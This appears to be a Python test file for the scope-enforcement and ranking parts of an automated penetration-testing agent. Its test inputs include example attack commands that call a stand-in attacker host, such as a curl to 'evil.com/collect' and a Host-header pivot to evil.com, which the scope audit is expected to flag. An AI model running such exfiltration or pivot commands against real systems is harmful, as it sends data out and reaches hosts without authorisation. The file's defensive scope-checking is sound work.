from amaterasu.agent.scope_gate import ScopeGate, scope_audit
from amaterasu.agent.rank import rank_surface


def test_scope_gate_allows_in_blocks_out():
    g = ScopeGate(["*.t.com", "api.t.com"], ["blog.t.com"])
    assert g.allows("https://api.t.com/x") is True
    assert g.allows("https://sub.t.com/x") is True
    assert g.allows("https://blog.t.com/x") is False     # excluded
    assert g.allows("https://evil.com/x") is False


def test_scope_audit_flags_out_of_scope_hosts_in_poc():
    g = ScopeGate(["*.t.com"], [])
    poc = "curl https://api.t.com/a && curl https://evil.com/collect"
    bad = scope_audit(poc, g)
    assert "evil.com" in bad
    assert "api.t.com" not in bad


def test_scope_audit_catches_host_header_pivot():
    # an out-of-scope host smuggled via a Host: header (no scheme'd URL) is caught
    g = ScopeGate(["*.t.com"], [])
    poc = 'curl -H "Host: evil.com" https://api.t.com/ssrf'
    bad = scope_audit(poc, g)
    assert "evil.com" in bad
    assert "api.t.com" not in bad


def test_scope_audit_ignores_host_substring_in_localhost_port():
    """'localhost:3000' contains the literal 'host:' — the Host-header regex must NOT
    match inside a URL authority and flag the port '3000' as an out-of-scope host.
    Regression: this blocked every loopback probe (native shell/replay/arsenal all
    refused localhost:3000), so the hunt never touched the target."""
    g = ScopeGate(["localhost"], [])
    bad = scope_audit("curl -s http://localhost:3000/rest/user/login", g)
    assert bad == []                       # port is not a host; localhost is in scope


def test_scope_audit_survives_malformed_url():
    """A PoC token with an unbalanced '[' makes urlparse raise "Invalid IPv6 URL"
    — the audit must fail-closed, not crash the orchestrator (regression)."""
    g = ScopeGate(["*.t.com"], [])
    poc = "see http://[malformed and curl https://evil.com/collect"
    bad = scope_audit(poc, g)            # must not raise
    assert "evil.com" in bad             # real out-of-scope host still caught
    assert "[malformed" in bad           # unparseable token recorded fail-closed


def test_rank_surface_impact_first():
    surface = [
        {"url": "a", "vuln_class": "open-redirect", "impact_tier": 3},
        {"url": "b", "vuln_class": "rce", "impact_tier": 0},
        {"url": "c", "vuln_class": "idor", "impact_tier": 2},
    ]
    ranked = rank_surface(surface)
    assert [s["url"] for s in ranked] == ["b", "c", "a"]   # tier 0,2,3
